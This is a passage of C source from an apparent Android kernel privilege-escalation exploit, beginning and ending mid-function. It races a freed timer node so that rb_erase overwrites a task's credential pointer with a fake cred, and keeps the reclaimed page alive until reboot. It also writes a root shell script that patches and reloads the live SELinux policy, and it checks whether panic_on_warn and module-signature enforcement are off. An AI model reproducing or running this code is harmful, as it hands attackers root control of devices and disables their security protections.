                                     (!atomic_load(&g_crashing) &&
                                      i >= g_crash_wait) ? 1u : 0u);
                        atomic_store(&g_stage_page->t[3], t3);
                        atomic_store(&g_stage_page->stage, 3);
                    }
                    /* No calibration wiring: the measured margin is
                     * diagnostic only, and the window keeps the iteration
                     * spin. */
                    for (i = 0; i < g_gate_spin; i++)
                        __asm__ volatile("" ::: "memory");
                }
            }
        }
    }
    if (g_arm_w >= 0)
    {
        char a = 'A';

        (void)write(g_arm_w, &a, 1);
        /* syscall()'s page was warmed by SYS_gettid before the window; the
         * close() wrapper was not, so it stays out of the window. */
        (void)syscall(SYS_close, g_arm_w);
        g_arm_w = -1;
    }
    stage_mark(4);
    syscall(SYS_execve, g_exec_path, argv, envp);
    if (g_stage_page)
    {
        atomic_store(&g_stage_page->err, (unsigned)errno);
        stage_mark(5);
    }
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    /* The target leads its own process group so the parent can tear down the
     * CLONE_VM helpers with it (timer-core-state-d-hardening-plan §3). */
    (void)setpgid(0, 0);
    atomic_store(&g_my_gen,
                 g_stage_page ? atomic_load(&g_stage_page->gen) : 0);
    atomic_store(&g_target_tgid, (int)getpid());
    {
        if (g_leader_away)
            (void)pin_at(pinning_find(&g_layout, "leader"), g_cpus.locker[0],
                         "target");
        else if (pin_request(pinning_find(&g_layout, "leader"), "target") < 0)
            _exit(126);
    }
    if (prepare_fragmented_range())
        _exit(110);
    if (g_gate_env && prepare_gate_range())
        _exit(117);
    for (int i = 0; i < LOCKERS; i++)
    {
        int p = spawn_vm_helper_arg(locker_fn, (void *)(uintptr_t)i);

        if (p < 0)
            _exit(111);
        if (i == 0)
            atomic_store(&g_locker0_pid, p);
    }
    if (g_gate_env && spawn_vm_helper(gate_fn) < 0)
        _exit(115);
    if (TRIGGER == TRIGGER_CORE_STATE)
    {
        int c;

        c = spawn_vm_helper(crasher_fn);

        if (c < 0)
            _exit(113);
        atomic_store(&g_crasher_pid, c);
        if (g_kill_dump)
        {
            int s = spawn_vm_helper(sentinel_fn);

            if (s < 0)
                _exit(116);
            atomic_store(&g_sentinel_pid, s);
        }
    }
    else if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    /*
     * The exit-work lever (plan §7).  The takeover thread exists now, so the
     * unshare gives this old main thread a private file table (a thread made
     * later would inherit it).  The opens are what its exit_files closes
     * between exit_mm and exit_notify, delaying Z past the crash's
     * coredump_wait request.  Runs before the parent's release; the parent
     * waits for prep_done so the lever is in place first.
     */
    if (g_order)
    {
        int n = 0, unshared = 0;

        if (!g_leader_away)
            logf("[!] exit lever: leader is not on a locker/little CPU; the "
                 "delay will be ~3x shorter\n");
        if (g_exit_files > 0)
        {
            struct rlimit rl;

            if (!getrlimit(RLIMIT_NOFILE, &rl) && rl.rlim_cur < rl.rlim_max)
            {
                rl.rlim_cur = rl.rlim_max;
                (void)setrlimit(RLIMIT_NOFILE, &rl);
            }
            if (syscall(SYS_unshare, CLONE_FILES) == 0)
            {
                unshared = 1;
                for (int i = 0; i < g_exit_files; i++)
                {
                    if (open("/dev/null", O_RDONLY) < 0)
                        break;
                    n++;
                }
            }
            else
                logf("[!] exit lever: unshare(CLONE_FILES) failed: %s\n",
                     strerror(errno));
        }
        if (g_stage_page)
        {
            atomic_store(&g_stage_page->prep_unshared, unshared);
            atomic_store(&g_stage_page->prep_nfiles, n);
            atomic_store(&g_stage_page->prep_done, 1);
        }
        if (n != g_exit_files)
            logf("[!] exit lever: opened %d/%d descriptors\n", n,
                 g_exit_files);
    }
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    /* TAXONOMY BUILD: 5 s instead of 0.4 s.  The trigger is measured slower
     * here than on the author's 6.12 target; a window that expires early sends
     * the parent down the join path while the child is still dying. */
    struct timespec pause = {.tv_nsec = 1000000};
    for (int i = 0; i < 5000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

/* The task-state letter and comm from ONE /proc/<pid>/stat read, or 0 on a
 * read/parse failure.  The comm (between the first '(' and the last ')') is
 * this sample's comm: the D-phase witness must not be a second, later read
 * (timer-core-state-d-hardening-plan §5 / RC4). */
static int task_state_comm(int pid, char *comm, size_t comm_n)
{
    char path[48], buf[512];
    int fd;
    ssize_t n;
    char st = 0;

    if (comm && comm_n)
        comm[0] = 0;
    snprintf(path, sizeof path, "/proc/%d/stat", pid);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    if (!timer_stat_parse(buf, &st, comm, comm_n))
        return 0;
    return (unsigned char)st;
}

/* The task-state letter from /proc/<pid>/stat, or 0.  The dump-kill arm reads
 * it for the sentinel: a 'D' after the zap is the TASK_UNINTERRUPTIBLE block in
 * exit_mm waiting for coredump_finish. */
static int task_state(int pid)
{
    return task_state_comm(pid, NULL, 0);
}

/* task_state_comm plus the thread's cumulative user+system ticks (USER_HZ):
 * the observer's one sample per loop (state, comm and ticks from the same
 * read).  The stat fields after the comm are fixed: state is field 3, utime
 * 14 and stime 15. */
static int task_state_times(int pid, char *comm, size_t comm_n,
                            unsigned long long *ticks)
{
    char path[48], buf[512];
    int fd, st = 0;
    ssize_t n;
    char *p;
    char c = 0;

    if (comm && comm_n)
        comm[0] = 0;
    *ticks = 0;
    snprintf(path, sizeof path, "/proc/%d/stat", pid);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    p = strrchr(buf, ')');
    if (!p || p[1] != ' ' || !p[2])
        return 0;
    if (!timer_stat_parse(buf, &c, comm, comm_n))
        return 0;
    st = (unsigned char)c;
    {
        unsigned long long v[12];
        char *q = p + 3; /* past ") " and the state letter */
        int k = 0;

        while (*q == ' ')
            q++;
        while (k < 12)
        {
            char *end;
            unsigned long long val = strtoull(q, &end, 10);

            if (end == q)
                break;
            v[k++] = val;
            q = end;
            while (*q == ' ')
                q++;
        }
        if (k >= 12)
            *ticks = v[10] + v[11]; /* utime + stime */
    }
    return st;
}

/* The observer histogram's letter class. */
static int obs_bucket(int st)
{
    switch (st)
    {
    case 'R': return 0;
    case 'S': return 1;
    case 'D': return 2;
    case 'Z':
    case 'X': return 3;
    case 0:   return 4;
    default:  return 5;
    }
}

/* The sleeping function from /proc/<pid>/wchan.  The observer is the target's
 * parent, so ptrace access admits the read.  Returns 0 when the file is
 * unreadable or reports the running-task 0. */
static int obs_wchan(int pid, char *buf, size_t n)
{
    char path[48];
    int fd;
    ssize_t r;

    snprintf(path, sizeof path, "/proc/%d/wchan", pid);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    r = read(fd, buf, n - 1);
    close(fd);
    if (r <= 0)
        return 0;
    buf[r] = 0;
    while (r > 0 && (buf[r - 1] == '\n' || buf[r - 1] == ' '))
        buf[--r] = 0;
    if (!r || (r == 1 && buf[0] == '0'))
        return 0;
    return 1;
}

struct kill_args { int target; int crasher; int sentinel; };

struct leader_obs
{
    int target;
    int crasher;
    int locker0; /* the slot-0 helper (the second hold's writer) */
    int hist;
    int spin;
    int landed;  /* the observer's pinned CPU, -1 = unpinned (for the log) */
};

/* The ordered release's process-table observations, done by the parent (a
 * different process: none of this is in the critical window).  'D' means the
 * old main thread is blocked on the gate's first hold; seeing it is what lets
 * the gate take the second hold (the safety rule is never release blind).
 * When the leader is next seen NOT in 'D', its exit_mm read has been granted
 * (the second hold is being handed the lock); the stamp is recorded for the
 * timeline but does NOT release the crash -- a release there leaves the
 * second hold as a write holder, and the crash's fault handler waits it out
 * (validation 2026-12-10).  The gate releases the crash at the second-hold
 * request.  A comm of "yexec" on the tgid is de_thread()'s pid exchange: the
 * takeover has passed its last fatal-signal check.  All times go into the
 * shared page for the run record and the checker. */
static _Atomic int g_obs_stop;

/* A spare verified CPU for the observer (not the victim, logger, gate, crash
 * or a locker); -1 when none is free (the observer stays unpinned). */
static int pick_observer_cpu(void)
{
    unsigned used = 0;

    if (g_cpus.victim >= 0 && g_cpus.victim < 32)
        used |= 1u << g_cpus.victim;
    if (g_cpus.log >= 0 && g_cpus.log < 32)
        used |= 1u << g_cpus.log;
    if (g_gate_cpu >= 0 && g_gate_cpu < 32)
        used |= 1u << g_gate_cpu;
    if (g_crash_cpu >= 0 && g_crash_cpu < 32)
        used |= 1u << g_crash_cpu;
    for (int i = 0; i < g_cpus.n_locker; i++)
        if (g_cpus.locker[i] >= 0 && g_cpus.locker[i] < 32)
            used |= 1u << g_cpus.locker[i];
    for (int i = 0; i < g_n_avail; i++)
    {
        int c = g_avail[i];

        if (c >= 0 && c < 32 && !(used & (1u << c)))
            return c;
    }
    return -1;
}

/* The second-hold queue-entry sequence, shared by both triggers' d arm
 * (timer-core-state-d-hardening-plan §4 + §13): after the arm stamp appears,
 * require the stamp before the first hold's return (the timing precondition),
 * then wait for the slot-0 helper in state 'D' (its writer waiter is in the
 * rwsem wait list behind the leader's read) while the first hold has not
 * returned and the leader is still blocked (state D, non-yexec — a kernel
 * state proof that the leader's read was not granted; it closes the window
 * where the gate thread's t_h1_end store lags the actual release).  Records
 * t_h2_queued.  Every failure fails closed: SCHED_ERR_* is recorded and 0 is
 * returned. */
static int observer_queue_entry(struct leader_obs *o)
{
    struct plant_stage *pg = g_stage_page;
    unsigned long long t0, arm = 0, h1;

    if (!pg)
        return 0;
    t0 = now_ns();
    while (now_ns() - t0 < ARM_WAIT_NS)
    {
        arm = atomic_load(&pg->t_h2_arm);
        if (arm)
            break;
    }
    if (!arm)
    {
        atomic_store(&pg->sched_err, SCHED_ERR_NO_H2);
        return 0;
    }
    h1 = atomic_load(&pg->t_h1_end);
    if (h1 && h1 < arm)
    {
        atomic_store(&pg->sched_err, SCHED_ERR_LATE_ARM);
        return 0;
    }
    if (o->locker0 <= 0)
    {
        atomic_store(&pg->sched_err, SCHED_ERR_H2_NOT_QUEUED);
        return 0;
    }
    {
        unsigned long long t1 = now_ns();
        char comm[32];

        for (;;)
        {
            int s = task_state(o->locker0);

            if (s == 'D')
            {
                int lst;

                /* Fail fast if the hold released inside the wait, then prove
                 * the leader is still blocked on the first hold (state D,
                 * not yet exchanged) at the queue observation. */
                if (atomic_load(&pg->t_h1_end))
                {
                    atomic_store(&pg->sched_err, SCHED_ERR_LATE_ARM);
                    return 0;
                }
                lst = task_state_comm(o->target, comm, sizeof comm);
                if (lst != 'D' || strcmp(comm, "yexec") == 0)
                {
                    atomic_store(&pg->sched_err, SCHED_ERR_LATE_ARM);
                    return 0;
                }
                break;
            }
            if (!s)
            {
                /* the helper vanished: fail closed */
                atomic_store(&pg->sched_err, SCHED_ERR_H2_NOT_QUEUED);
                return 0;
            }
            if (atomic_load(&pg->t_h1_end))
            {
                atomic_store(&pg->sched_err, SCHED_ERR_LATE_ARM);
                return 0;
            }
            if (now_ns() - t1 >= ARM_WAIT_NS)
            {
                atomic_store(&pg->sched_err, SCHED_ERR_H2_NOT_QUEUED);
                return 0;
            }
        }
        atomic_store(&pg->t_h2_queued, now_ns());
    }
    {
        char wb[24];

        if (obs_wchan(o->locker0, wb, sizeof wb))
        {
            memcpy(pg->h2_queued_wchan, wb, sizeof wb);
            atomic_store(&pg->h2_queued_wchan_ok, 1);
        }
    }
    return 1;
}

/* Release the crasher only on the proven queue entry (core_state). */
static void observer_release_crash(struct leader_obs *o)
{
    if (!observer_queue_entry(o))
        return;
    atomic_store(&g_stage_page->t_crash_flag, now_ns());
    (void)kill(o->crasher, SIGSEGV);
}

static void *leader_observer(void *x)
{
    struct leader_obs *o = x;
    int T = o->target;
    int seen_d = 0, seen_run = 0, seen_gone = 0;
    int seen_exec_d = 0;
    unsigned long long exec_d_deadline = 0;
    int hist = o->hist, spin = o->spin;
    int hist_gone = 0;   /* the histogram's own pid-exchange latch */
    int last_bucket = -1; /* the last letter recorded in obs_tr */
    int last_ph = -1;    /* the phase of the last sample (streak detection) */
    int cpu_seen[2] = {0, 0};
    unsigned long long last_ts = 0;
    int oc;

    oc = pick_observer_cpu();
    if (oc >= 0 && pin_cpu(oc, "observer") == 0)
        o->landed = oc;
    else
        o->landed = -1;
    if (hist && g_stage_page)
        atomic_store(&g_stage_page->obs_hist, 1);
    while (!atomic_load(&g_obs_stop))
    {
        char comm[32];
        unsigned long long ts, ticks = 0;
        int st, yexec, y;

        /* One /proc/<T>/stat read per loop: state, comm and ticks from the
         * same sample.  The phase witness (arm block) and the histogram's
         * phase label are this sample's comm; the exchange latch below is
         * monotonic. */
        ts = now_ns();
        st = task_state_times(T, comm, sizeof comm, &ticks);
        yexec = strcmp(comm, "yexec") == 0;
        y = g_obs_post ? 1 : yexec;
        if (!seen_gone && yexec)
        {
            seen_gone = 1;
            if (g_stage_page)
                atomic_store(&g_stage_page->t_leader_gone, ts);
        }
        if (hist && g_stage_page)
        {
            struct plant_stage *pg = g_stage_page;
            unsigned ph;
            int b;

            if (yexec)
                hist_gone = 1;
            b = obs_bucket(st);
            ph = hist_gone ? 1u : 0u;
            if (!cpu_seen[ph])
            {
                cpu_seen[ph] = 1;
                atomic_store(&pg->obs_cpu[ph][0], ticks);
            }
            atomic_store(&pg->obs_cpu[ph][1], ticks);
            if (!atomic_load(&pg->obs_t_first))
                atomic_store(&pg->obs_t_first, ts);
            if (last_ts && ts - last_ts > atomic_load(&pg->obs_max_gap))
                atomic_store(&pg->obs_max_gap, ts - last_ts);
            last_ts = ts;
            atomic_store(&pg->obs_t_last, ts);
            atomic_fetch_add(&pg->obs_n, 1);
            atomic_fetch_add(&pg->obs_cnt[ph][b], 1);
            if (b == 2)
            {
                if (!atomic_load(&pg->obs_first_d[ph]))
                    atomic_store(&pg->obs_first_d[ph], ts);
                atomic_store(&pg->obs_last_d[ph], ts);
                if (!atomic_load(&pg->obs_wchan_ok[ph]))
                {
                    char wb[24];

                    if (obs_wchan(T, wb, sizeof wb))
                    {
                        memcpy(pg->obs_wchan[ph], wb, sizeof wb);
                        atomic_store(&pg->obs_wchan_ok[ph], 1);
                    }
                }
                if (ph == 1 && (last_bucket != 2 || last_ph != 1))
                {
                    unsigned ns = atomic_fetch_add(&pg->obs_post_streaks, 1) + 1;

                    if (ns == 2 && !atomic_load(&pg->obs_post2_d))
                        atomic_store(&pg->obs_post2_d, ts);
                    if (ns == 2 && !atomic_load(&pg->obs_post2_wchan_ok))
                    {
                        char w2[24];

                        if (obs_wchan(T, w2, sizeof w2))
                        {
                            memcpy(pg->obs_post2_wchan, w2, sizeof w2);
                            atomic_store(&pg->obs_post2_wchan_ok, 1);
                        }
                    }
                }
            }
            last_ph = (int)ph;
            if (b != last_bucket)
            {
                unsigned ntr = atomic_load(&pg->obs_ntr);

                if (ntr < (unsigned)(sizeof pg->obs_tr / sizeof pg->obs_tr[0]))
                {
                    pg->obs_tr[ntr].t = ts;
                    pg->obs_tr[ntr].c = (unsigned char)b;
                    atomic_store(&pg->obs_ntr, ntr + 1);
                }
                else
                    atomic_fetch_add(&pg->obs_tr_overflow, 1);
                last_bucket = b;
            }
        }
        if (!seen_d)
        {
            if (st == 'D' && !g_obs_no_d)
            {
                int armed = 0;

                seen_d = 1;
                if (g_stage_page)
                {
                    /* The phase is a fact of this sample: the takeover's
                     * "yexec" comm means the pid exchange already happened;
                     * only a readable non-yexec comm with the latch clear is
                     * a pre-exchange D.  A failed read is post. */
                    int phase = timer_d_phase_probe(seen_gone, y);

                    atomic_store(&g_stage_page->t_leader_d, ts);
                    atomic_store(&g_stage_page->d_phase, phase);
                    /* Both triggers arm only on a proven pre-exchange D
                     * (timer-d-arm-phase-check-plan.md; the core_state
                     * hardening plan §2; core_state's arm is always d). */
                    if (timer_d_arm_ok(g_arm_mode, phase))
                    {
                        atomic_store(&g_stage_page->h2_go, 1);
                        armed = 1;
                    }
                }
                if (armed)
                {
                    if (o->crasher > 0)
                        observer_release_crash(o);
                    else
                        (void)observer_queue_entry(o);
                }
            }
        }
        else if (!seen_run)
        {
            /* First sample after 'D' that is not 'D': the read lock is
             * released (the second hold is being handed the lock).  A 'Z'
             * sample means the run/exit window was missed; releasing then is
             * late for the takeover's read, but still after the read's
             * release, so it is no worse than not releasing. */
            if (st && st != 'D')
            {
                seen_run = 1;
                if (g_stage_page)
                    atomic_store(&g_stage_page->t_leader_run, now_ns());
            }
        }
        /*
         * The takeover's killable read: after the pid exchange the tgid is
         * the exec thread, so a 'D' here is exec_mmap's
         * mmap_read_lock_killable waiting on the old mm's lock (the second
         * hold).  TASK_KILLABLE masks to the TASK_REPORT 'D' letter.  The
         * window is bounded: a granted read leaves no 'D' and the plant's
         * class is the exec-succeeded one.
         */
        if (seen_gone && !seen_exec_d)
        {
            if (!exec_d_deadline)
                exec_d_deadline = now_ns() + 200000000ull;
            if (st == 'D')
            {
                seen_exec_d = 1;
                if (g_stage_page)
                    atomic_store(&g_stage_page->t_exec_d, now_ns());
            }
            else if (now_ns() > exec_d_deadline)
                seen_exec_d = 1; /* no read wait observed: granted */
        }
        if (seen_d && seen_run && seen_gone && seen_exec_d)
            break;
        /* The arm-window spin (timer-core-state-d-hardening-plan §4 Change
         * 3): while the exec is inside the first hold and the d arm has not
         * seen its D, poll back to back instead of sleeping 200 us; before
         * t4 and after seen_d/h1 the cadence stays.  TIMER_OBS_SPIN keeps
         * its diagnostic shape. */
        {
            int arm_spin = g_stage_page && !seen_d &&
                           g_arm_mode == TIMER_ARM_D &&
                           atomic_load(&g_stage_page->t[4]) &&
                           !atomic_load(&g_stage_page->t_h1_end);

            if (!arm_spin &&
                !(spin && hist && g_stage_page && !seen_gone &&
                  atomic_load(&g_stage_page->t[4])))
                usleep(200);
        }
    }
    return NULL;
}

static void log_observer_cpu(const struct leader_obs *o)
{
    if (o->landed >= 0)
        logf("[cpu] observer landed cpu%d\n", o->landed);
    else
        logf("[!] observer: no spare cpu; unpinned\n");
}

static void *kill_dump_thread(void *x)
{
    struct kill_args *a = x;
    int sent = a->sentinel, crasher = a->crasher, seen = 0;

    if (!sent || !crasher)
    {
        logf("[!] dump kill: sentinel=%d crasher=%d missing\n", sent, crasher);
        return NULL;
    }
    logf("[+] dump kill: sentinel=%d crasher=%d\n", sent, crasher);
    /* The sentinel is the only mm user whose exit is not otherwise blocked:
     * before the zap it sleeps in pause() (S); the zap's SIGKILL starts its
     * do_exit, and exit_mm finds core_state set and waits in TASK_UNINTERRUPTIBLE
     * (D) for coredump_finish.  D here means the zap has happened. */
    for (int i = 0; i < 6000; i++) /* up to 3 s at 500us */
    {
        int st = task_state(sent);

        if (st == 'D')
        {
            seen = 1;
            break;
        }
        if (!st)
            break;
        usleep(500);
    }
    /* R3b.10 boundary: record, do not log.  An fsync here is a syscall in the
     * window the dump kill exists to shape; the parent logs the note at the
     * verdict.  The SIGKILL is still the first action. */
    g_dump_kill_seen = (seen && kill(crasher, SIGKILL) == 0) ? 1 : 0;
    g_dump_kill_pid = crasher;
    return NULL;
}

/* The parked process is the fake cred page's lifetime (see hold_forever).
 * Two best-effort guards keep it alive short of a deliberate SIGKILL:
 *   - oom_score_adj -1000, the GhostLock victim's rule
 *     (src/core/session/victim_process.cpp): lmkd must never select it;
 *   - a new session, so a teardown that kills the Shizuku/UserService
 *     process group does not reach it.
 * SIGTERM/SIGHUP are ignored for the same reason.  Nothing here may fail the
 * run: a refusal is logged and the run continues.  Called once at startup,
 * before the exploit window; the exploit's children reset the dispositions
 * at their fork sites (an ignored signal survives execve). */
static void holder_protect(void)
{
    const char adj[] = "-1000";
    int fd, adj_ok = 0, sid_ok;

    fd = open("/proc/self/oom_score_adj", O_WRONLY | O_CLOEXEC);
    if (fd >= 0)
    {
        adj_ok = write(fd, adj, sizeof(adj) - 1) == (ssize_t)(sizeof(adj) - 1);
        close(fd);
    }
    sid_ok = setsid() >= 0;
    if (!sid_ok)
    {
        /* Already a process-group leader: the group is ours already. */
        (void)setpgid(0, 0);
    }
    signal(SIGTERM, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    logf("[+] holder: oom_score_adj=%s session=%s\n",
         adj_ok ? "-1000" : "unchanged", sid_ok ? "detached" : "inherited");
}

/* A forked exploit child must not inherit the holder's ignored signals
 * (ignored dispositions survive execve, including the handoff worker's). */
static void child_restore_signals(void)
{
    signal(SIGTERM, SIG_DFL);
    signal(SIGHUP, SIG_DFL);
}

static void report_verdict(int code)
{
    char rec[64];
    int n;

    if (!g_verdict_stderr)
        return;
    g_verdict_stderr = 0;
    n = snprintf(rec, sizeof rec, "GLKVERDICT 1 %d\n", code);
    if (n > 0 && n < (int)sizeof rec)
        (void)write(STDERR_FILENO, rec, (size_t)n);
}

static void park_forever(const char *why)
{
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    report_verdict(g_timing_terminal_logged ? 5 : 2);
    for (;;)
        pause();
}

/* Success path for `fake`: the parked process keeps the reclaimed page alive
 * so the child's fake cred stays valid.  This is the expected end state, not
 * a fault: reboot is the only cleanup, and killing the holder risks a panic
 * (the page it charges must outlive every stale reference). */
static void hold_forever(void)
{
    logf("[+] done; fake cred page held by this process until reboot (expected)\n");
    fflush(stdout);
    report_verdict(0);
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/*
 * The sidecar the shared handoff core reads (`$0.conf`): the target list the
 * service staged, plus the parameters the core and its timer wrapper need.
 * The fake-cred child has a fixed envp[], so nothing can ride the environment.
 */
static void write_handoff_sidecar(const char *script)
{
    char path[256];
    char lines[HANDOFF_MAX_TARGETS][HANDOFF_TARGET_MAX];
    int count = 0;
    FILE *out;

    if (g_handoff_targets_path)
    {
        FILE *in = fopen(g_handoff_targets_path, "r");

        if (in)
        {
            while (count < HANDOFF_MAX_TARGETS &&
                   fgets(lines[count], HANDOFF_TARGET_MAX, in))
            {
                size_t n = strlen(lines[count]);

                while (n > 0 && (lines[count][n - 1] == '\n' ||
                                 lines[count][n - 1] == '\r'))
                    lines[count][--n] = '\0';
                if (n > 0)
                    count++;
            }
            fclose(in);
        }
    }
    snprintf(path, sizeof(path), "%s.conf", script);
    out = fopen(path, "w");
    if (!out)
        return;
    /* The timer's log is stdout (the service captures it); the core keeps its
     * own line stream there and appends nothing to a file. */
    fprintf(out, "LOG=''\nSAFE_MODE=0\nVRKO_SELINUX_BLOCK='auto'\n"
                 "MODULE_PATH=''\nMODULE_KO=''\nTARGETS='");
    /* App-generated wire entries: no single quote can appear (paths and
     * package names only), so the value needs no escaping here. */
    for (int i = 0; i < count; i++)
        fprintf(out, "%s\n", lines[i]);
    fprintf(out, "'\n");
    /* The SecureGuard patch directory the service staged (plan §17): the core's
     * sgpatch_load reads it; an unset or quote-bearing value is written empty,
     * where the core logs `staged=none` and continues. */
    {
        const char *sgpatch_dir = getenv("GHOSTLOCK_SGPATCH_DIR");

        if (sgpatch_dir && sgpatch_dir[0] && !strchr(sgpatch_dir, '\''))
            fprintf(out, "SGPATCH_DIR='%s'\n", sgpatch_dir);
        else
            fprintf(out, "SGPATCH_DIR=''\n");
        /* Lab override for the gate's armed check (plan §18). */
        fprintf(out, "SGPATCH_FORCE='%d'\n",
                getenv("GHOSTLOCK_SGPATCH_FORCE") ? 1 : 0);
    }
    fclose(out);
    (void)chmod(path, 0644);
}

/* The shared core, written verbatim, plus the one call that runs it. */
static void write_ksu_script(void)
{
    FILE *out = fopen(HANDOFF_SCRIPT_PATH, "w");

    if (!out)
        return;
    fputs(kHandoffScript, out);
    /* The worker's identity before the module load, while SELinux is still
     * permissive (the stage script carries the fake cred's domain). */
    fputs("\necho \"[stage] worker uid=$(id -u) euid=$(id -ru) "
          "ctx=$(cat /proc/self/attr/current 2>&1)\"\n", out);
    {
        /* SELinux pointer-write repairs: checkreqprot and policycap[] are
         * overwritten by the pointer value's other bytes; reload the live
         * policy (which re-derives policycap[] via security_load_policycaps)
         * and reset the cached checkreqprot. Same two steps as GhostLock's W1
         * fixup. */
        fputs(
            "\necho 0 > /sys/fs/selinux/checkreqprot 2>/dev/null\n"
            "TPOL=/data/local/tmp/.timer_selinux_policy\n"
            "T_I=1\n"
            "T_LRC=1\n"
            "while [ \"$T_I\" -le 3 ]; do\n"
            "  if cat /sys/fs/selinux/policy >\"$TPOL\" 2>/dev/null; then\n"
            "    T_HDR=$(od -An -tx1 -N8 \"$TPOL\" 2>/dev/null | tr -d ' ')\n"
            "    if [ \"$T_HDR\" = \"8cff7cf908000000\" ]; then\n"
            "      T_CONF=$(od -An -tu1 -j23 -N1 \"$TPOL\" 2>/dev/null | tr -d ' ')\n"
            "      if [ -n \"$T_CONF\" ]; then\n"
            "        T_CONF=$(printf '\\\\0%03o' \"$((T_CONF | 192))\")\n"
            "        printf '%b' \"$T_CONF\" | dd of=\"$TPOL\" bs=1 seek=23 count=1 conv=notrunc 2>/dev/null\n"
            "      fi\n"
            "      load_policy \"$TPOL\" >/dev/null 2>&1 &\n"
            "      T_LP=$!\n"
            "      (sleep 8; kill -9 \"$T_LP\" 2>/dev/null) &\n"
            "      T_SP=$!\n"
            "      wait \"$T_LP\" 2>/dev/null\n"
            "      T_LRC=$?\n"
            "      kill \"$T_SP\" 2>/dev/null\n"
            "      echo \"[stage] selinux repair attempt=$T_I rc=$T_LRC enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) checkreqprot=$(cat /sys/fs/selinux/checkreqprot 2>/dev/null)\"\n"
            "      [ \"$T_LRC\" -eq 0 ] && break\n"
            "    else\n"
            "      echo \"[stage] selinux repair attempt=$T_I bad header=$T_HDR\"\n"
            "    fi\n"
            "  else\n"
            "    echo \"[stage] selinux repair attempt=$T_I policy dump failed\"\n"
            "  fi\n"
            "  T_I=$((T_I + 1))\n"
            "  sleep 1\n"
            "done\n"
            "rm -f \"$TPOL\"\n", out);
    }
    fputs("\nhandoff_run\n", out);
    fclose(out);
    (void)chmod(HANDOFF_SCRIPT_PATH, 0755);
    write_handoff_sidecar(HANDOFF_SCRIPT_PATH);
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

/* Readable from the shell domain; 0 means in permissive mode. */
static int read_enforce_quiet(void)
{
    FILE *f = fopen("/sys/fs/selinux/enforce", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    return value;
}

static int read_enforce(void)
{
    int value = read_enforce_quiet();

    logf("[ksu] selinux enforce=%d\n", value);
    return value;
}

/* /sys/module/module/parameters/sig_enforce: 1 = module signatures enforced
 * (CONFIG_MODULE_SIG_FORCE / module.sig_enforce=1), 0 = not enforced, -1 =
 * unreadable (missing parameter is "not enforced", like the native W1s). */
static int read_sig_enforce_quiet(void)
{
    FILE *f = fopen("/sys/module/module/parameters/sig_enforce", "r");
    int c;

    if (!f)
        return errno == ENOENT ? 0 : -1;
    c = fgetc(f);
    fclose(f);
    if (c == 'Y' || c == 'y' || c == '1')
        return 1;
    if (c == 'N' || c == 'n' || c == '0')
        return 0;
    return -1;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
    /* The explicit verdict (timer/arm_mode.h), filled from the recorded
     * facts and consumed by timer_arm_next(). */
    int outcome;
    int d_phase;
    int kill_reason;
    int arm;
    /* The timing verifier (timer-timing-verifier-plan.md): reaped = waitpid
     * ran (a store could have happened); timing_miss = the hold-short
     * predicate rejected the plant; timing carries the measurements. */
    int reaped;
    int timing_miss;
    struct timer_timing timing;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

typedef int (*stage_probe_fn)(void *ctx); /* 1 = landed, 0 = not */

static int probe_enforce_off(void *ctx)
{
    (void)ctx;
    return read_enforce_quiet() == 0 ? 1 : 0;
}

static int probe_panic_on_warn_off(void *ctx)
{
    (void)ctx;
    return read_panic_on_warn() == 0 ? 1 : 0;
}

static int probe_sig_enforce_off(void *ctx)
{
    (void)ctx;
    return read_sig_enforce_quiet() == 0 ? 1 : 0;
}

/* The timing stamps, read parent-side from the shared stage page. */
static struct timer_timing plant_timing(void)
{
    struct timer_timing t;

    memset(&t, 0, sizeof(t));
    if (!g_stage_page)
        return t;
    return timer_timing_eval(g_arm_mode,
                             atomic_load(&g_stage_page->d_phase),
                             atomic_load(&g_stage_page->t_leader_d),
                             atomic_load(&g_stage_page->t_h1_end),
                             atomic_load(&g_stage_page->t_h2_arm),
                             atomic_load(&g_stage_page->t_h2_queued),
                             atomic_load(&g_stage_page->t_crash_flag),
